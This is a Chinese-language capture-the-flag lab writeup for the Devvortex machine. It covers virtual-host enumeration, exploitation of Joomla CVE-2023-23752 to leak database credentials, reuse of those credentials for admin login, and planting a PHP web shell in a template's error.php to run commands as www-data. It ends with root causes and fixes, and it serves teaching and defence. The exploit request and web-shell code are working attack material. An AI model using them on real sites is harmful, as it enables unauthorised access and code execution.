# Devvortex — Writeup

## 目标与攻击路径

本题从靶机初始状态开始，考察对外 Web 服务的侦察、Joomla 安全问题分析和 Web 服务端执行边界。

完整路径：

1. 通过 HTTP Host 请求头枚举发现 Joomla 虚拟主机；
2. 检查 Joomla 的标准 robots.txt，发现管理和 API 路径；
3. 从公开版本清单确认 Joomla 4.2.6；
4. 利用 CVE-2023-23752 的 Web Services 访问控制缺陷读取应用配置；
5. 发现数据库账户与 Joomla Super User 账户复用了同一组凭据；
6. 通过 Joomla 的 Cassiopeia 模板编辑器修改 PHP 文件；
7. 通过 HTTP 请求触发 PHP-FPM 执行代码，以 www-data 身份读取 Flag。

## 1. 侦察公开网站与 HTTP 服务

先确认目标提供的 Web 服务：

~~~bash
$ nmap -sC -sV -p80 <TARGET>
~~~

直接访问目标 IP 的公开网站，检查 Contact 页面中的业务联系信息：

~~~bash
$ curl -sS http://<TARGET>/contact.html | grep -Eo '[[:alnum:]._%+-]+@[[:alnum:].-]+'
hello@devvortex.test
~~~

联系邮箱给出了公司使用的域名。将该名称映射到目标 IP，方便后续使用浏览器和工具访问：

~~~text
<TARGET_IP> devvortex.test
~~~

这里的域名来自公开业务页面，而不是题目预先提供的网络配置。它只是侦察线索；仍需通过 HTTP Host 请求确认目标是否承载其他虚拟主机。

这里需要区分 DNS 解析与 HTTP 虚拟主机选择：

- hosts 文件只负责让客户端把主机名解析到目标 IP。
- 多个 HTTP 虚拟主机可以共用同一个 IP 和 TCP 端口。
- 客户端请求中的 HTTP `Host` 请求头告诉 Nginx 要访问哪个站点，Nginx 再根据该值选择对应的虚拟主机配置。

因此，虚拟主机枚举并不等同于 DNS 子域名枚举。这里测试的是同一个目标 IP 对不同 HTTP Host 值的响应。

使用公开网站作为固定请求入口，枚举可能的虚拟主机名称：

~~~bash
$ ffuf -ac -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://devvortex.test/ -H 'Host: FUZZ.devvortex.test'
~~~

`-u` 指定固定的目标 URL，`-H` 让 ffuf 在每次请求中替换 Host 请求头里的 `FUZZ`。当某个值匹配到另一个虚拟主机时，页面内容、响应长度或状态通常会与默认站点不同；`-ac` 可以帮助过滤统一的默认响应。

发现候选名称后，使用目标 IP 和显式 Host 请求头确认：

~~~bash
$ curl -i -H 'Host: dev.devvortex.test' http://<TARGET>/
~~~

响应来自 Joomla 站点，而不是公开的企业展示页面。这说明两个站点共用 HTTP 服务，但由不同的虚拟主机配置提供内容。

如果使用浏览器直接访问新发现的主机名，需要在 hosts 文件中补充该名称；如果使用 curl、Burp 或其他代理直接连接目标 IP，则可以继续通过 Host 请求头选择站点，不必提前添加隐藏站点名称。

## 2. 从 robots.txt 发现 Joomla 管理与 API 路径

读取 Joomla 站点的 robots.txt：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' http://<TARGET>/robots.txt | grep -E '^(User-agent:|Disallow: /(administrator|api)/)'
User-agent: *
Disallow: /administrator/
Disallow: /api/
~~~

Joomla 的标准 robots.txt 会列出不希望搜索引擎抓取的系统目录，其中包括管理后台和 Web Services API。这里的规则为后续检查提供了线索。

需要注意，robots.txt 不是访问控制机制。Disallow 只是在告诉遵守 Robots Exclusion Protocol 的爬虫不要抓取指定路径，并不会阻止普通访客直接请求这些地址。真正的访问限制仍然必须由 Web 服务器和应用本身实施。

## 3. 识别 Joomla 版本

检查 Joomla 对外提供的版本清单：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' http://<TARGET>/administrator/manifests/files/joomla.xml
~~~

响应中的版本字段为：

~~~xml
<version>4.2.6</version>
~~~

这里应以实际公开的版本元数据为依据，而不是根据页面外观或文件名推测版本。

Joomla 官方安全公告将 4.0.0 至 4.2.7 列为 CVE-2023-23752 的受影响版本，4.2.8 修复了该问题。因此，识别出的 4.2.6 落在受影响范围内。

参考：[Joomla 官方安全公告 — CVE-2023-23752](https://developer.joomla.org/security-centre/894-20230201-core-improper-access-check-in-webservice-endpoints.html)。

## 4. 理解 Web Services API 的响应格式

Joomla 4 提供 Web Services API。该 API 使用 JSON:API 格式，因此客户端应通过 HTTP `Accept` 请求头声明对应的媒体类型：

~~~http
Accept: application/vnd.api+json
~~~

`Accept` 是 HTTP 内容协商机制的一部分，表示客户端希望接收什么格式的响应。它本身不是绕过认证的参数，也不是 CVE 的触发条件。若请求没有声明 API 所需的媒体类型，服务端可能不会返回预期的 JSON:API 响应。

检查应用配置接口：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' -H 'Accept: application/vnd.api+json' 'http://<TARGET>/api/index.php/v1/config/application?public=true' | jq -r '.. | objects | to_entries[]? | select(.key == "user" or .key == "password" or .key == "db" or .key == "host") | "\(.key)=\(.value)"'
user=lewis
password=P4ntherg0t1n5r3c0n##
db=joomla
host=localhost
~~~

响应中包含应用配置的数据库连接字段。这里使用递归查询，是因为 JSON:API 的 `data` 内容可能把不同配置属性放在不同的资源对象中；不应假设用户名、密码、数据库名称和主机名一定处于同一个对象里。

需要区分两个概念：

- `Accept: application/vnd.api+json` 负责声明响应媒体类型；
- `public=true` 是该接口请求中的查询参数。

真正的问题是受影响版本的 Joomla Web Services 端点没有正确执行访问控制检查，未认证请求因此能够读取本应受到保护的配置数据。不能把这个问题简化成“只要在任意 Joomla API 后面加上 `public=true` 就能读取配置”。

CVE-2023-23752 属于 Web Services 端点访问控制不正确。匿名请求越过了本应阻止未认证用户读取敏感配置的边界，泄露内容包括数据库连接用户名和密码。

## 5. 从配置泄露到 Joomla 管理员登录

上一步获得的数据库连接用户名为 `lewis`，密码为：

~~~text
P4ntherg0t1n5r3c0n##
~~~

数据库账户与 Joomla 用户账户本来是两个不同的身份。数据库凭据泄露并不意味着它们必然能够登录 CMS；本靶机之所以可以继续利用，是因为初始化数据中，数据库账户 `lewis` 与 Joomla Super User 账户复用了同一组密码。

访问 Joomla 管理入口：

~~~text
http://dev.devvortex.test/administrator/
~~~

使用以下凭据登录：

~~~text
Username: lewis
Password: P4ntherg0t1n5r3c0n##
~~~

这一步体现了凭据复用的风险：原本只用于应用连接数据库的密码，一旦通过配置泄露暴露给未认证用户，就可能进一步变成后台登录凭据。

## 6. 分析模板文件权限与 PHP 执行边界

登录后进入 Joomla 的站点模板管理界面：

1. 打开 System 中的 Site Templates；
2. 选择 Cassiopeia；
3. 进入 Details and Files；
4. 在模板文件列表中找到 `error.php`。

模板编辑器是 Joomla 提供的正常管理功能。拥有相应权限的管理员可以通过后台编辑模板文件；而模板目录中的 PHP 文件会由 PHP-FPM 处理。

但不能因此假设模板目录里的每个文件都可写。当前靶机保留了明确的文件权限差异：`index.php` 是只读文件，而 `error.php` 允许 Web 服务账户写入。因此，能够登录后台并不意味着所有模板文件都可以任意修改；需要检查具体文件的可写状态。

在 `error.php` 文件开头、原有 Joomla PHP 代码之前，加入以下靶场验证代码：

~~~php
<?php
if (isset($_GET['cmd'])) {
    header('Content-Type: text/plain');
    echo shell_exec($_GET['cmd']);
    exit;
}
?>
~~~

不要删除原有模板代码。尤其要保留 Joomla 的初始化检查，例如：

~~~php
defined('_JEXEC') or die;
~~~

将处理代码放在该检查之前，是为了让当前靶场的验证处理程序在 Joomla 的模板初始化检查之前执行。

保存后，通过 HTTP 请求验证执行身份：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' 'http://<TARGET>/templates/cassiopeia/error.php?cmd=id%20-un'
www-data
~~~

返回结果为 `www-data`，说明 PHP 代码确实由 Web 服务执行，且当前执行账户是 `www-data`。

这里需要区分原题资料与当前靶机的触发方式：部分公开 Writeup 通过访问不存在的页面触发 Joomla 的 404 模板；本 Lab 的独立 E2E 验证的是直接请求 `error.php`。这是因为当前验证代码被放在原有 Joomla 初始化检查之前，直接请求该文件也能执行。两种方式都不是 CVE 本身，真正取得文件编辑能力的前提仍然是先获得具有模板编辑权限的后台账户。

## 7. 读取 Web Flag

确认执行身份后，通过同一个 PHP 文件读取 Web 服务账户目录中的 Flag：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' 'http://<TARGET>/templates/cassiopeia/error.php?cmd=cat%20/home/www-data/user.txt'
TTP{...}
~~~

提交目标实际返回的完整 Flag。

## 漏洞根因与修复

### Joomla Web Services 访问控制缺陷

CVE-2023-23752 的根因是受影响版本的 Web Services 端点没有正确限制未认证请求访问受保护的数据。应升级到修复版本，并进一步迁移到仍受支持的 Joomla 版本。升级后还应验证匿名用户不能通过 API 读取数据库密码、密钥或其他敏感配置。

### 数据库与 CMS 管理账户凭据复用

数据库连接账户与 CMS 管理账户应使用不同的密码。数据库密码泄露不应直接转化为后台管理员登录权限。应为不同服务和身份配置独立凭据，并限制数据库账户只拥有应用运行所需的数据库权限。

### 管理后台模板编辑权限

模板编辑器属于高权限管理功能。应限制能够修改 PHP 模板文件的管理员数量，保护后台入口，启用多因素认证，并对模板文件变更进行审计。若生产环境不需要在线编辑模板，应考虑禁用相关编辑功能。

### PHP-FPM 运行权限

PHP 文件最终以 PHP-FPM 进程的系统账户执行。应遵循最小权限原则，避免 Web 服务账户读取无关用户目录、备份文件、密钥和系统配置。应用文件与可写数据目录也应分离，避免 Web 服务账户拥有不必要的代码修改权限。

## 复现边界与参考资料

本 Lab 的公开企业展示页使用公开的 Esigned HTML 模板进行重建，并非 HTB 原始私有站点源码。Joomla 部分使用官方 4.2.6 程序包；配置泄露、管理后台和模板编辑均来自真实 Joomla 组件行为，不是模拟 API 或伪造的后台界面。

- Joomla! Project — [CVE-2023-23752: Improper access check in webservice endpoints](https://developer.joomla.org/security-centre/894-20230201-core-improper-access-check-in-webservice-endpoints.html)。
- Joomla! Documentation — [Robots.txt file](https://docs.joomla.org/Robots.txt)，说明 Joomla 默认 robots.txt 对管理和 API 目录的爬虫排除规则。
- RustBelt RedTeam Forge — [Devvortex write up](https://forge.b7h30.com/CTF/HTB/Devvortex/devvortex%20write%20up/)，用于对照原题的虚拟主机枚举、robots.txt、Joomla 配置泄露和模板编辑路径。
- Persecure — [HTB: Devvortex](https://persecure.info/2026/11/14/htb-devvortex/)，用于对照原题从 Web 初始访问继续到后续 Linux 阶段的整体路径。
